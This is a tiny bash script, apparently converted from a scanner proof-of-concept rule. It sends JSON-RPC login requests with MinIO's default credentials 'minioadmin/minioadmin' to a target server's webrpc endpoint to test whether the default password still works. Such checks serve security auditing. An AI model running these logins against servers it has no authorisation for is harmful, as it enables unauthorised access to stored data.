#!/bin/bash
# Converted from pocs\minio-default-password.yml


echo "Using ./bin/httpie.exe to run rule poc10..."
./bin/httpie.exe POST "$1/minio/webrpc" "Content-Type:application/json" "{\"id\":1,\"jsonrpc\":\"2.0\",\"params\":{\"username\":\"minioadmin\",\"password\":\"minioadmin\"},\"method\":\"Web.Login\"}"

echo "Using ./bin/httpie.exe to run rule poc20..."
./bin/httpie.exe POST "$1/minio/webrpc" "Content-Type:application/json" "{\"id\":1,\"jsonrpc\":\"2.0\",\"params\":{\"username\":\"minioadmin\",\"password\":\"minioadmin\"},\"method\":\"web.Login\"}"
